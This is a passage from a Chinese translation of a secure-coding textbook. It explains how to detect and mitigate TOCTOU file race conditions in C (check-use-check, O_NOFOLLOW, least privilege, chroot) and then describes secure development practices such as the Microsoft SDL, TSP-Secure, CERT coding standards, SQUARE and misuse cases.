18 if (write(fd, userbuf, userlen) < userlen) {
/* handle write error */
```

此代码在 `lstat()` 调用与随后的 `open()` 调用之间存在 TOCTOU 竞态条件，因为这两个函数都作用于可异步于程序执行进行操纵的文件名。

可以通过以下方式应用检查-使用-检查模式：

- 1. 对文件名调用 `lstat()`
- 2. 调用 `open()` 打开文件
- 3. 对 `open()` 返回的文件描述符调用 `fstat()`
- 4. 比较 `lstat()` 和 `fstat()` 调用返回的文件信息，以确保文件相同

此解决方案在示例 8.18 中所示。

### 示例 8.18. 使用检查-使用-检查检测竞态条件

点击此处查看代码图像

```
01 char *filename = /* file name */;
02 char *userbuf = /* user data */;
03 unsigned int userlen = /* length of userbuf string */;
04
05 struct stat lstat_info;
06 struct stat fstat_info;
07 int fd;
08
09 if (lstat(filename, &lstat_info) == -1) {
10 /* handle error */
11 }
12
13 fd = open(filename, O_RDWR);
14 if (fd == -1) {
15 /* handle error */
16 }
17
18 if (fstat(fd, &fstat_info) == -1 ) {
19 /* handle error */
20 }
21
22 if (lstat_info.st_mode == fstat_info.st_mode &&
23 lstat_info.st_ino == fstat_info.st_ino &&
24 lstat_info.st_dev == fstat_info.st_dev) {
25 if (write(fd, userbuf, userlen) < userlen) {
26 /* handle error */
27 }
28 }
```

尽管此代码无法消除竞态条件，但可以检测任何试图利用竞态条件将文件替换为符号链接的行为。因为 `fstat()` 作用于文件描述符而非文件名，所以传递给 `fstat()` 的文件必须与打开的文件相同。`lstat()` 函数不跟随符号链接，但 `open()` 会跟随。使用 `st_mode` 字段比较模式足以检查符号链接。

使用 `st_ino` 字段比较 i-节点，并使用 `st_dev` 字段比较设备，可确保传递给 `lstat()` 的文件与传递给 `fstat()` 的文件相同。此解决方案由 The CERT C Secure Coding Standard [Seacord 2008] 进一步描述，“POS35-C. 检查符号链接存在时避免竞态条件。”

某些系统提供 `O_NOFOLLOW` 标志以帮助缓解此问题。该标志由 POSIX.1-2008 标准要求，因此随着时间的推移将变得更加可移植。如果设置了该标志且提供的 `file_name` 是符号链接，则打开将失败。

### 示例 8.19. 使用 O_NOFOLLOW 标志

点击此处查看代码图像

```
1 char *file_name = /* something */;
2 char *userbuf = /* something */;
3 unsigned int userlen = /* length of userbuf string */;
4
int fd = open(file_name, O_RDWR | O_NOFOLLOW);
if (fd == -1) {
  /* handle error */
}
write(fd, userbuf, userlen);
```

此解决方案完全消除了竞态窗口。本节描述的两种解决方案都不检查或解决硬链接问题。此问题及其解决方案由 *CERT C安全编码标准* [Seacord 2008] 进一步描述，“POS01-C. 处理文件时检查链接的存在。”通常不需要检查符号链接的存在，该问题最好通过使用操作系统提供的机制来控制对文件的访问来解决。只有当您的应用程序承担了安全责任时（例如，需要防止用户互相攻破的 HTTP 服务器），检查符号链接的存在才是必要的。

## 消除竞态对象

竞态条件之所以存在，部分原因是某些对象（竞态对象）由并发执行流共享。如果可以消除共享对象或移除其共享访问，则不可能存在竞态漏洞。本节基于通过移除竞态对象来缓解竞态条件漏洞的概念，提出了一些常识性安全实践。

### 了解共享内容

就像教导年幼的儿童共享他人饮用杯的危险一样，程序员需要意识到共享软件资源所固有的危险。能够维护状态的资源在竞态条件方面值得关注。确定共享内容始于识别并发的源头（即参与共享的参与者）。

同一计算机的任何两个并发执行流都共享对该计算机设备和各种系统提供资源的访问权限。在最重要且最易受攻击的共享资源中，文件系统位居前列。Windows 系统还有另一个关键共享资源：注册表。

系统提供的共享容易被忽略，因为它看起来与软件领域相距甚远。在一个目录中创建文件的程序可能会受到更靠近根目录几个层级的目录中竞态条件的影响。对注册表键的恶意更改可能会移除软件所需的权限。通常，针对系统提供的共享资源的最佳缓解策略与系统管理有关，而非软件工程——系统资源应使用最小访问权限进行保护，并定期安装系统安全补丁。

软件开发人员还应通过移除对系统提供资源的不必要使用来最小化漏洞暴露。例如，Windows `ShellExecute()` 函数可能是打开文件的一种便捷方式，但该命令依赖注册表来选择应用于文件的应用程序。调用 `CreateProcess()` 并明确指定应用程序，优于依赖注册表。

一般来说，进程级并发增加了共享对象的数量。并发进程通常在子进程创建时继承全局变量和系统内存，包括当前目录和进程权限等设置。只要子进程和父进程无法修改共享对象，这种继承就不会产生竞态对象。例如，大多数全局变量不能在进程之间作为竞态对象，因为全局变量是被复制而不是共享。

然而，进程继承机制确实会导致任何通过句柄共享的打开对象（尤其是文件）成为相关进程之间竞态对象的候选者。这种暴露潜在风险大于未打开的文件，因为子进程会继承在创建子进程时打开的文件的父进程访问权限。继承打开文件相关的另一个潜在漏洞是，这可能会不必要地填充子进程的文件描述符表。在最坏的情况下，这些不必要的条目可能导致子进程的文件描述符表填满，从而导致拒绝服务。所有这些原因都表明，在 fork 子进程之前，最好关闭所有打开的文件，也许除了 `stdin`、`stdout` 和 `stderr`。

UNIX `ptrace()` 函数也引发了关于共享资源的严重担忧。执行 `ptrace()` 的进程本质上对跟踪目标的资源拥有无限访问权限。这包括对所有内存和寄存器值的访问。程序员最好避免使用 `ptrace()`，除非是调试等应用程序，在这些应用中，对另一进程内存的完全控制是必不可少的。

线程级并发导致最大程度的共享，并相应地提供了最多的竞态对象机会。对等线程共享所有系统提供和进程提供的共享对象，但它们也共享所有全局变量、动态内存和系统环境变量。例如，在线程中更改 `PATH` 变量或当前目录必须在所有对等线程的上下文中查看。在线程中最小化使用全局变量、静态变量和系统环境变量，可最大限度地减少对潜在竞态对象的暴露。





## 使用文件描述符，而非文件名

与文件相关的竞争条件中的竞争对象通常不是文件本身，而是文件所在的目录。例如，符号链接利用攻击依赖于更改目录项，或者可能更改目录树中更高层级的条目，从而改变文件名的目标。一旦文件被打开，只要通过其文件描述符访问该文件，而不是访问作为竞争对象的文件名所在的目录，该文件就不会受到符号链接攻击。许多与文件相关的竞争条件可以通过使用 `fchown()` 而非 `chown()`、`fstat()` 而非 `stat()`，以及 `fchmod()` 而非 `chmod()` 来消除 [Wheeler 2003]。没有文件描述符对应函数的 POSIX 函数，包括 `link()`、`unlink()`、`mkdir()`、`rmdir()`、`mount()`、`umount()`、`lstat()`、`mknod()`、`symlink()` 和 `utime()`，应谨慎使用，并视为可能会创建竞争条件。Windows 中仍然存在与文件相关的竞争条件，但可能性要小得多，因为 Windows API 鼓励使用文件句柄而非文件名。

## 控制对竞争对象的访问

竞争条件的状态变更属性指出：“至少一个（并发）控制流必须改变竞争对象的状态（在多个流都有访问权限时）。” 这表明，如果许多进程对共享对象仅具有并发读取访问权限，则该对象保持不变且不存在竞争条件（尽管可能存在与竞争无关的机密性问题）。本节将探讨其他减少对状态变更属性暴露的技术。

## 最小权限原则

有时可以通过降低进程特权来消除竞争条件，而有时降低特权仅仅是限制暴露；但最小权限原则仍然是缓解竞争条件以及其他漏洞的明智策略。

竞争条件攻击通常涉及一种策略，即攻击者导致受害代码执行攻击者通常不具备（或不应具备）权限的功能。当然，最终目标是受害者拥有 root 权限。另一方面，如果执行竞争窗口的进程特权不高于攻击者，那么利用攻击所能获得的收益也很少。

可以通过多种方式应用最小权限原则来缓解竞争条件：

- 尽可能避免以提升的特权运行进程。
- 当进程必须使用提升的特权时，这些特权通常应在获取共享资源访问权限之前，使用 POSIX 特权管理函数将其放弃，或者使用 `CreateRestrictedToken()` 或 `AdjustTokenPrivileges()`（Windows）。
- 创建文件时，权限应仅限于所有者。（如有必要，文件的权限可以稍后通过文件描述符进行调整。）某些函数，例如 `fopen()` 和 `mkstemp()`，需要先调用 `umask()` 来建立创建权限。

## 安全目录

验证文件访问权限的算法不仅必须检查文件本身的权限，还必须检查从父目录一直到文件系统根目录的每个包含目录的权限。John Viega 和 Matt Messier [Viega 2003] 为 UNIX 提出了这样的算法。他们的代码通过使用检查-使用-检查模式来避免进程间竞争条件，以确保当前目录沿目录树向上每一步推进的完整性。这种使用当前目录的方式需要小心，以避免多线程应用程序中的竞争条件，但除此之外，它是验证目录可信度的可靠方法。CERT C 安全编码标准 [Seacord 2008]，“FIO15-C. 确保文件操作在安全目录中执行”，也包含验证指定目录是否安全的解决方案。

## Chroot 监狱

提供安全目录结构的另一种技术是 chroot 监狱，它在大多数 UNIX 系统中都可用。调用 `chroot()` 实际上会建立一个具有自己的目录树和根目录的隔离文件目录。新的树可以防范应用于包含目录的“..”、符号链接及其他利用攻击。chroot 监狱需要小心实现以确保安全 [Wheeler 2003]。调用 `chroot()` 需要超级用户权限，并且在监狱中执行的代码不得以 root 身份运行，以免有可能绕过隔离目录。

## 容器虚拟化

容器提供轻量级虚拟化，可让您隔离进程和资源，而无需提供完整虚拟化的指令解释机制及其他复杂性。容器可以被视为监狱的高级版本，用于隔离文件系统；分离进程 ID、网络命名空间等；并限制内存和 CPU 等资源的使用。

这种虚拟化形式通常几乎不带来任何开销，因为虚拟分区中的程序使用操作系统的正常系统调用接口，不需要经历模拟或在中间虚拟机中运行，这与 VMware 等全系统虚拟化的情况不同。

容器虚拟化适用于 Linux（lxc、OpenVZ）、Windows（Virtuozzo）和 Solaris。标准 Linux 支持仍在成熟过程中，并包含已知的安全漏洞。商业版本或 OpenVZ（Linux 的分支）更为先进。

## 暴露

避免通过用户界面或其他 API 暴露文件系统目录结构或文件名。更好的方法可能是让用户指定一个键作为标识符。然后可以通过哈希表或其他数据结构将此键映射到文件系统中的特定文件，而无需直接将文件系统暴露给攻击者。

## 竞争检测工具

竞争条件已得到广泛研究，并提出和开发了许多用于其检测和预防的工具。本节概述了三类竞争条件工具，对工具及其一些关键特征进行了简要的代表性考察。

### 静态分析

静态分析工具在不实际执行软件的情况下分析软件中的竞争条件。该工具解析源代码（或在某些情况下解析二进制可执行文件），有时依赖于用户提供的搜索信息和条件。静态分析工具会报告明显的竞争条件，有时会根据感知风险对每个报告项进行排名。

竞争条件检测已被证明是一个 NP 完全问题 [Netzer 1990]。因此，静态竞争检测工具提供近似识别。此外，C 和 C++ 是难以进行静态分析的语言，部分原因在于 C 中的指针和指针运算，以及 C++ 中的动态分派和模板等特性。因此，所有静态分析算法都容易出现一些假阴性（未识别的漏洞）和频繁的假阳性（错误识别的漏洞）。假阳性需要软件开发人员进行调查。

### 动态分析

动态竞争检测工具通过将检测与程序的实际执行相结合，克服了静态工具的一些问题。这种方法的优势在于工具可以使用真实的运行时环境。仅分析实际执行流程的额外好处是产生的假阳性较少，程序员需要考虑的假阳性也较少。动态检测的主要缺点是（1）动态工具无法考虑未走过的执行路径，以及（2）动态检测通常会带来显著的运行时开销。

一个著名的商业工具是 Intel Corporation 的 Thread Checker。Thread Checker 对 Linux 和 Windows C++ 代码进行线程竞争和死锁的动态分析。Helgrind 是 Valgrind 包中的工具之一。它捕获涉及 POSIX 线程库的错误，但可能会被其他线程原语的使用所干扰（例如，Linux 中的 `futex()` 系统调用）。Helgrind 适用于用 C、C++ 和 Fortran 编写的程序。Helgrind 会使性能下降 100 倍；因此，它仅适用于测试目的，而不适用于运行时保护方案。

### 8.7. 总结

文件 I/O 是漏洞的温床。许多此类漏洞允许无特权和未经授权的用户对特权文件执行操作。这很容易导致意外的信息丢失，在更严重的情况下，可能允许攻击者在易受攻击的机器上获得 root 权限。

安全地执行文件 I/O 非常困难，需要深入了解文件系统、操作系统和 API。使文件 I/O 更加复杂的是，您可能事先不知道软件部署的平台上正在使用哪些文件系统，而且可移植 API 往往不安全，因为安全功能在不同平台和文件系统之间有所不同。

竞争条件是最微妙、最难发现且最容易被利用的文件 I/O 漏洞之一。其微妙之处在于其根源：并发性。并发代码在智力上比顺序代码更复杂。它更难编写、更难理解、更难测试。竞争条件的微妙之处已为人所知多年并得到广泛研究，但避免竞争条件并没有“银弹”。

竞争条件漏洞可分为两大类：（1）由多线程进程内部的线程（受信任控制流）之间的交互引起的漏洞，以及（2）易受攻击软件外部的并发执行（不受信任流）引起的漏洞。针对受信任线程漏洞的主要缓解策略是使用同步原语消除竞争条件。

来自不受信任进程的竞争条件是许多著名文件相关漏洞的根源，例如符号链接漏洞和与临时文件相关的漏洞。同步原语对于来自不受信任进程的竞争漏洞价值不大。相反，缓解需要旨在消除共享资源的存在的策略。



竞争对象和/或仔细限制对这些竞争对象的访问。

已开发出许多工具，用于静态或动态定位竞争条件。这些工具中的大多数都存在严重缺陷。在计算上无法准确识别所有竞争条件，因此大多数静态工具会产生大量的假阳性和假阴性。另一方面，动态工具的执行时间成本很高，并且无法发现实际执行流之外的竞争条件。许多静态和动态检测工具都无法检测来自不可信进程的竞争条件。

尽管存在缺陷，许多竞争检测工具已证明其能够发现甚至经过大量测试的代码中的竞争条件。

## 第 9 章 推荐实践

与 Noopur Davis、Chad Dougherty、Nancy Mead 和 Robert Mead 合著

1. Noopur Davis 是 Davis Systems 的主创，该公司自 1993 年起提供软件流程管理咨询服务。Chad Dougherty 是卡内基梅隆大学计算机科学学院的系统/软件工程师。Nancy Mead 是卡内基梅隆大学软件工程研究所（SEI）CERT 计划的首席研究员。Robert Mead 是澳大利亚昆士兰政府首席信息官办公室的信息安全计划主任。

> 恶是人们对他人所相信的东西。相信他人有恶是一种罪过，但这很少是个错误。
> ——Henry Lewis Mencken，《门肯文粹》

本书的每一章（本章和简介除外）都提供了可能导致漏洞的各种编程错误的详细示例，以及可能的解决方案或缓解策略。然而，许多不针对特定漏洞类别或利用方式的广泛缓解策略可以应用于提高已部署应用程序的整体安全性。

本章整合了有关缓解策略、技术和工具的信息，这些信息有助于在 C 和 C++（及其他语言）中开发和部署安全软件。此外，它还提供了前几章中未包含的具体建议。

不同的缓解措施通常最好由担任不同软件开发角色的个人来应用——程序员、项目经理、测试人员等等。缓解措施可能适用于单个个人（例如个人编码习惯）或适用于整个团队的决策（例如开发环境设置）。因此，本章中描述的一些缓解策略直接涉及开发人员，而其他缓解策略对开发人员的影响则更为间接。

### 9.1. 安全开发生命周期

安全开发生命周期（SDL）是由微软开发的一种软件开发安全保证流程，由图 9.1 所示的七个阶段中的安全实践组成 [Howard 2006]。本章也按照这些阶段进行组织。

2. www.microsoft.com/security/sdl/default.aspx.

![](img/306ff08bf9633cc820247ee762b7c9da_287_0.png)

图 9.1. 安全开发生命周期（© 2010 Microsoft Corporation。保留所有权利。根据 Creative Commons Attribution-NonCommercial-ShareAlike 3.0 Unported 许可授权。）

SDL 与流程无关，可与多种软件开发流程一起使用，包括瀑布模型、螺旋模型和敏捷开发。SDL 的设计旨在减少企业级软件开发中的漏洞数量和严重程度。它专门针对微软的开发实践和业务驱动因素进行定制。自 2004 年起，SDL 在微软内部使用已成为强制性要求。

Dan Kaminsky [Kaminsky 2011] 进行的一项纵向研究使用模糊测试来识别 Microsoft Office 和 OpenOffice 中可利用或可能可利用的漏洞，表明 SDL 已帮助微软改善软件安全性。图 9.2 显示，Microsoft Office 中可利用或可能可利用的漏洞数量从 Microsoft Office 2003 的 126 个减少到 Microsoft Office 2010 的仅 7 个。

![](img/306ff08bf9633cc820247ee762b7c9da_288_0.png)

图 9.2. Office 与 OpenOffice 中的漏洞（来源：[Kaminsky 2011]）

尽管有证据表明 SDL 已帮助改善微软的软件安全性，但它 *是* 为满足微软自身需求而非更广泛软件开发社区的需求而设计的。为满足更广泛软件开发社区的需求，微软发布了 *Microsoft SDL 的简化实现* [Microsoft 2010]，该实现基于微软使用的 SDL 流程，但将 SDL 缩减到更易管理的规模。SDL 根据非专有的 Creative Commons 许可证授权。它与平台和技术无关，适合任何规模的开发组织。

简化版 SDL 由有限数量的培训模块、流程和工具支持。然而，微软和 CERT 正在通过使用 CERT 和其他地方开发的解决方案来增强 SDL。本章中描述了其中许多培训模块、流程和工具。表 9.1 显示了这些资源和工具与 SDL 核心实践的映射。

表 9.1. 资源和工具与简化版 SDL 的映射

| SDL 核心实践 | 资源 | 工具 |
| :--- | :--- | :--- |
| 核心安全培训 | 安全培训（第 9.2 节） | — |
| 安全和隐私要求 | The CERT C Secure Coding Standard, The CERT C++ Secure Coding Standard, SQUARE, 用例/误用案例（第 9.3 节） | SQUARE 工具（第 9.3 节） |
| 创建质量门禁/缺陷基准 | — | — |
| 安全和隐私风险评估 | — | — |
| 建立设计要求 | 安全软件开发原则（第 9.4 节） | — |
| 攻击面分析/缩减 | 攻击面（第 9.4 节） | — |
| 威胁建模 | Microsoft（第 9.4 节） | SDL 威胁建模工具（第 9.4 节） |
| 使用批准的工具 | — | — |
| 弃用不安全的函数 | — | — |
| 执行静态分析 | 源代码分析实验室（SCALe）（第 9.5 节） | Compass/ROSE 和 CERT ROSE 检查器（第 9.5 节）线程角色分析 |
| 执行动态分析 | — | 仿佛无限范围（AIR）整数（第 9.5 节）安全增强的开源 C 编译器（第 9.5 节） |
| 模糊测试 | — | 基础模糊测试框架（BFF）、故障观察引擎（FOE）、Drazer（第 9.6 节） |
| 攻击面审查 | — | 攻击面分析器 1.0（第 9.6 节） |
| 事件响应计划 | CSIRT 管理 漏洞处理和修复 | — |
| 最终安全审查 | 安全保证案例 | — |
| SDL 流程：响应 | CSIRT 事件响应 | — |

### TSP-Secure

面向安全软件开发的团队软件流程（TSP-Secure）的设计旨在解决一些可能导致易受攻击软件的不精确软件工程实践：缺乏明确的安全目标、角色不明确、规划和跟踪不足、在软件开发生命周期早期未能识别安全风险，以及或许最重要的是，在软件开发生命周期结束前忽视安全和质量。TSP-Secure 是一种基于 TSP 的方法，可以可预测地提高所开发软件的安全性。

SEI 的团队软件流程提供了一个框架、一组流程和有纪律的方法，用于在团队和个人层面应用软件工程原则 [Humphrey 2002]。使用 TSP 生产的软件缺陷比当前实践生产的软件少一到两个数量级（每千行代码 0 到 0.1 个缺陷，而非每千行代码 1 到 2 个缺陷）[Davis 2003]。

TSP-Secure 扩展了 TSP，以更直接地关注软件应用程序的安全性。TSP-Secure 从三个方面解决安全软件开发问题。首先，因为安全软件并非偶然构建而成，TSP-Secure 解决安全规划问题。此外，因为进度压力和人员问题阻碍了最佳实践的实施，TSP-Secure 有助于构建自导式开发团队，并让这些团队负责自己的工作。其次，因为安全和质量密切相关，TSP-Secure 有助于在整个产品开发生命周期中管理质量。最后，因为构建安全软件的人员必须了解软件安全问题，TSP-Secure 包含面向开发人员的安全意识培训。

### 规划和跟踪

TSP-Secure 团队制定自己的计划。初始规划活动包括选择用于实现项目的编程语言，并为这些语言准备安全编码标准。还会选择静态分析工具，并定义第一轮静态分析规则。安全开发策略已制定，其中包括诸如何时进行威胁建模、在开发生命周期中何时运行静态分析工具，以及如何使用建模和分析的指标来改进开发策略等决策。下一轮规划在项目启动会上进行，该启动会在三到四天内举行九次会议，如图 9.3 所示。启动会由合格的团队教练主持。在 TSP-Secure 启动会上，团队成员对工作及其执行方法达成共识，制定详细计划以指导工作，并获得对计划的管理支持。





![](img/306ff08bf9633cc820247ee762b7c9da_290_0.png)

### 图 9.3. 安全启动

在 TSP-Secure 启动结束时，团队和管理层就团队如何推进项目达成一致。随着近期计划中的任务完成，团队会进行重新启动，详细规划下一轮工作。每个周期结束时也会进行复盘，除其他规划、流程和质量问题外，还会评估安全流程、工具和指标，并根据结果进行调整。重新启动类似于启动，但持续时间稍短。规划与重新规划的循环会持续进行，直到项目完成。

启动后，团队执行其计划并管理自身工作。TSP 教练与团队合作，帮助团队成员收集和分析进度和质量数据，遵循其流程，跟踪问题和风险，维护其计划，跟踪目标进度，并向管理层报告状态。

## 质量管理

交付在已发布软件中的缺陷是软件开发生命周期中引入的总缺陷的百分比。TSP-Secure 质量管理策略是在软件开发生命周期中设置多个缺陷清除点。增加缺陷清除点可以提高在缺陷引入后尽快发现缺陷的可能性，从而更容易修复问题，更容易确定和解决根本原因。

每个缺陷清除活动可以被视为一个过滤器，它从软件产品中清除一定比例的可能导致漏洞的缺陷，而其他可能导致漏洞的缺陷则会逃过过滤器并留在软件中，如图 9.4 所示。软件开发生命周期中的缺陷清除过滤器越多，软件产品在发布时留下的可能导致漏洞的缺陷就越少。

![](img/306ff08bf9633cc820247ee762b7c9da_291_0.png)

### 图 9.4. 过滤漏洞

缺陷在清除时进行测量。缺陷测量让团队成员了解自己与目标的差距，帮助他们决定是进入下一步还是停止并采取纠正措施，并指出在哪里修复流程以实现目标。缺陷测量越早，组织在软件开发生命周期早期采取纠正措施的时间就越多。

软件开发人员必须了解影响其软件的安全方面。因此，TSP-Secure 包含一个意识研讨会，向参与者介绍一组有限的安全问题。TSP-Secure 研讨会从常见漏洞概述开始。还介绍了用于解决漏洞常见原因的设计、实现和测试实践。

### 9.2. 安全培训

教育在应对未来网络安全挑战方面发挥着关键作用，例如设计将安全编程原则和实践整合到教育课程中的课程体系 [Taylor 2012]。为帮助指导这一过程，国家科学基金会计算机与信息科学与工程司（CISE）和教育与人力资源司（EHR）共同赞助了安全软件教育峰会（SESS），该峰会于 2010 年 10 月在华盛顿特区举行。峰会的目标是制定路线图，展示如何最好地向学生和当前专业人士传授强健、安全的编程概念和实践，并确定所需资源和必须克服的问题。峰会提出了十项具体建议，这些建议是根据路线图制定的 [Burley 2011]。这些建议包括以下内容：

- 1. 要求所有大学生至少修读一门计算机安全课程：
  - a. 对于 CS 专业学生，重点关注技术主题，例如如何将安全设计原则应用于各种应用程序。
  - b. 对于非 CS 专业学生，重点关注提高对计算机安全基本概念的认识。
- 2. 使用创新教学方法，加强各类学生群体的计算机安全知识基础。

卡内基梅隆大学计算机科学系自 2007 年以来一直将 CS 15-392“安全编程”作为计算机科学选修课开设。国土安全部（DHS）赞助的软件保障课程项目将此课程作为可与各种项目结合开设的本科软件保障课程示例 [Mead 2010]。卡内基梅隆大学信息网络学院还在其信息技术信息安全硕士（MSIT-IS）方向中开设了 14-735“安全软件工程”。目前，包括斯蒂文斯理工学院、普渡大学、佛罗里达大学、圣克拉拉大学和圣约翰费舍学院在内的多所大学和学院正在开设类似课程。

对具备创建安全软件系统技能的软件开发人员的当前和预计需求表明，除其他外，安全编程教育存在明确的额外能力需求 [Bier 2011]。增加能力部分可以通过提高学习者的生产力和效率来实现——即让越来越多的学习者以越来越快的速度完成课程材料。然而，对吞吐量的需求与对质量的需求相匹配。学生必须能够应用所学知识，并能够学习新事物。有效的安全编程需要在高层次理论、详细的编程语言专业知识以及在开发安全软件的背景下应用两者的能力之间取得平衡。

为满足这些需求，卡内基梅隆大学开放学习计划与 CERT 合作开发了一门在线安全编程课程，该课程汇集专家内容，确保高质量学习，并可扩展以满足快速增长的需求。

- 3. https://oli.cmu.edu/courses/future-2/secure-coding-course-details/

SEI 和 CERT 还提供更传统的专业培训。可用的 SEI 培训课程部分列表如下：“使用 SQUARE 方法进行安全需求工程”、“使用 OCTAVE 方法评估信息安全风险”、“支持网络安全的软件保障方法”、“任务风险诊断”、“C 和 C++ 中的安全编程”、“支持网络安全的软件保障方法”以及“创建和管理 CSIRT 概述”。

### 9.3. 需求

### 安全编码标准

安全编码的一个基本要素是有据可查且可强制执行的编码标准。编码标准鼓励程序员遵循一套由项目和组织要求确定的统一规则和指南，而不是由程序员的熟悉程度或偏好决定。

CERT 通过基于 wiki 的社区流程，协调安全研究人员、语言专家和软件开发人员开发安全编码标准。超过 1,200 名贡献者和审阅者参与了 CERT 安全编码标准 wiki 上安全编码标准的开发 [SEI 2012a]。CERT 的安全编码标准已被思科和甲骨文等公司采用。在使用安全编码标准的其他要求中，2013 财年国防授权法案包括如下表述：

- 4. www.gpo.gov/fdsys/pkg/BILLS-112s3254pcs/pdf/BILLS-112s3254pcs.pdf.

> 次协调员应与首席信息官协调，为受控系统的部门计划经理制定指导和方向，要求其如下：

- (1) 要求提供证据，证明政府软件开发和维护组织及承包商在计算机软件编码方面符合以下要求：
- (A) 在软件开发、升级和维护活动期间，遵守部门批准的安全编码标准，包括通过使用检查和评估。

使用安全编码标准定义了一组要求，可据此评估源代码的符合性。安全编码标准提供了一种衡量标准，用于评估和对比软件安全性、安全性、可靠性及相关属性。忠实应用安全编码标准可以消除已知源代码相关漏洞的引入。截至目前，CERT 已发布 C 语言 [Seacord 2008] 和 Java [Long 2012] 的安全编码标准，并正在制定 C++ [SEI 2012b] 和 Perl [SEI 2012e] 的标准。

CERT C 安全编码标准 1.0 版是用于符合性测试的 C 语言标准的官方版本，可作为 Addison-Wesley 出版的图书获得 [Seacord 2008]。它专门针对由以下标准定义的 C 编程语言版本而开发：

- ISO/IEC 9899:1999，*编程语言—C，第二版* [ISO/IEC 1999]
- 技术勘误 TC1、TC2 和 TC3
- ISO/IEC TR 24731-1，*C 语言库扩展，第 I 部分：边界检查接口* [ISO/IEC 2007]
- ISO/IEC TR 24731-2，*C 语言库扩展，第 II 部分：动态分配函数* [ISO/IEC TR 24731-2:2010]

wiki 上当前的 *CERT C 安全编码标准* 版本 [SEI 2012d] 正在更新以支持 C11 [ISO/IEC 2011]，并修改为与 ISO/IEC TS 17961 C 安全编码规则 [Seacord 2012a] 兼容。

## 安全质量需求工程




需求工程的传统角色是确定系统需要做什么。然而，安全往往关乎让软件避免不应该做的事情。我们知道如何编写功能规格说明来描述代码应该做什么，但关于如何表达涉及系统不应该做什么的安全约束，我们了解得较少。当安全需求没有被有效定义时，在实施之前，无法有效评估系统的成功或失败。安全需求在需求获取过程中常常缺失。缺乏经过验证的方法被认为是导致这一问题的因素之一。

一项早期研究发现，在开发周期早期引入安全分析和安全工程实践的投资回报率在12%到21%之间 [Soo Hoo 2001]。美国国家标准与技术研究院（NIST）报告称，在安全性和可靠性方面存在缺陷的软件每年给经济造成595亿美元的故障和维修损失 [NIST 2002]。安全需求不足的成本表明，即使在这个领域取得微小的改进，也将具有很高的价值。

由SEI开发并应用于一系列客户案例研究的安全质量需求工程过程（SQUARE）用于获取和分析安全需求 [Xie 2004, Chen 2004]。原始的SQUARE方法论 [Mead 2005] 包含九个步骤，但已扩展以涵盖隐私和采购。步骤1到4是先决步骤。

- 1. 就定义达成一致。就定义达成一致是安全需求工程的先决条件。在给定的项目中，团队成员往往基于其先前经验心中有各自的定义，但这些定义不一定一致。没有必要自行制定定义。互联网安全术语表第2版（RFC 4949）[Internet Security 2007] 和《软件工程知识体系指南》[Bourque 2005] 等来源提供了一系列可供选择或定制的定义。

- 2. 识别资产和安全目标。必须识别并优先排序组织及待开发信息系统需要保护的资产及其相关安全目标。不同的利益相关者有不同的目标。例如，人力资源领域的利益相关者可能关注维护人事记录的机密性，而金融领域的利益相关者可能关注确保财务数据未经授权不被访问或修改。

- 3. 开发工件。缺乏包括运行概念、简明陈述的项目目标、记录的正常使用和威胁场景、误用案例以及支持需求定义所需的其他文档在内的文档，可能导致混淆和沟通不畅。

- 4. 执行风险评估。根据组织的需求，有多种风险评估方法可供选择。步骤3中的工件为风险评估过程提供输入。威胁建模也可以为风险评估提供重要支持。风险评估的结果可以帮助识别高优先级的安全风险。

- 5. 选择获取技术。当存在多类利益相关者时，选择获取技术非常重要。当存在不同文化背景的利益相关者时，更正式的获取技术（如结构化访谈）可能有效。在其他情况下，获取可能只是与主要利益相关者坐下来试图了解其安全需求。在SQUARE案例研究中，最成功的方法是加速需求方法（ARM）。

- 6. 获取安全需求。在此步骤中，应用所选的需求获取技术。大多数获取技术都提供关于如何执行获取的详细指导。

- 7. 分类需求。分类使需求工程师能够区分基本需求、目标（期望的需求）以及可能存在的架构约束。这种分类有助于随后的优先级排序活动。

- 8. 优先级排序需求。优先级排序可以从成本/收益分析中受益，以确定哪些安全需求相对于其成本具有较高的回报。分析层次过程（AHP）是一种优先级排序方法，它通过需求的成对比较来进行优先级排序。

- 9. 需求检查。检查可以在不同程度的正式性下进行，从Fagan检查到同行评审。在案例研究中，Fagan检查最有效。检查完成后，组织应拥有一组初步的优先级安全需求。

## 使用/误用案例

安全误用案例 [Alexander 2003; Sindre 2000, 2002] 是用例的一种变体，用于从攻击者的角度描述场景。就像用例已被证明在记录正常使用场景方面有效一样，误用案例在记录入侵者使用场景以及最终识别安全需求方面也有效 [Firesmith 2003]。类似的概念已被描述为滥用案例 [McDermott 1999, 2001]。表9.2显示了安全用例和误用案例之间的差异 [Firesmith 2003]。

### 表9.2. 误用案例与安全用例的差异

| | 误用案例 | 安全用例 |
|---|---|---|
| 用途 | 分析和指定安全威胁 | 分析和指定安全需求 |
| 成功标准 | 攻击者成功 | 应用程序成功 |
| 由谁产生 | 安全团队 | 安全团队 |
| 由谁使用 | 安全团队 | 需求团队 |
| 外部参与者 | 攻击者，用户 | 用户 |
| 驱动因素 | 资产漏洞分析、威胁分析 | 误用案例 |

### 表9.3. 应用程序特定的误用案例

误用案例名称：在ATM处冒充客户

**摘要：**
误用者成功让ATM相信他或她是合法用户。因此，误用者被授予访问ATM客户服务的权限。

**前提条件：**
- 1. 误用者持有合法用户的有效身份识别和身份验证手段，或
- 2. 误用者持有无效的身份识别和身份验证手段，但与有效手段非常相似，以至于ATM无法区分，或
- 3. ATM系统已损坏，接受本应被拒绝的身份识别和身份验证手段。

| 误用者交互 | 系统交互 |
|---|---|
| 请求访问 | 请求身份识别和身份验证 |
| 错误识别和错误身份验证 | 授予访问权限 |

**后置条件：**
- 1. 误用者可以使用可供被冒充的合法用户使用的所有客户服务，且
- 2. 在系统日志（如果有）中，将显示ATM是由合法用户访问的。

与用例一样，误用案例可以是向系统的客户或最终用户传达可能威胁的有效工具——使他们能够就成本和质量属性权衡做出明智的决策。误用案例也可以用于识别潜在威胁并获取安全需求。

### 9.4. 设计

系统的架构和设计对最终系统的安全性有显著影响。如果架构和设计有缺陷，本书中的任何内容都无法使您的系统安全。Len Bass和同事描述了创建能够抵御、检测和从攻击中恢复的安全系统架构的策略 [Bass 2013]。

软件架构也应用于实施和强制执行安全软件开发原则。例如，如果您的系统在不同时间需要不同的特权，请考虑将系统划分为不同的相互通信的子系统，每个子系统都有一组适当的特权。这种架构允许需要执行特权任务的非特权进程与保留提升特权以执行安全关键操作的另一个进程进行通信。例如，在UNIX系统上，可以使用以下步骤序列来实现：

- 1. 初始化需要特权的对象。
- 2. 使用 `socketpair()` 构建通信通道，然后 `fork()`。




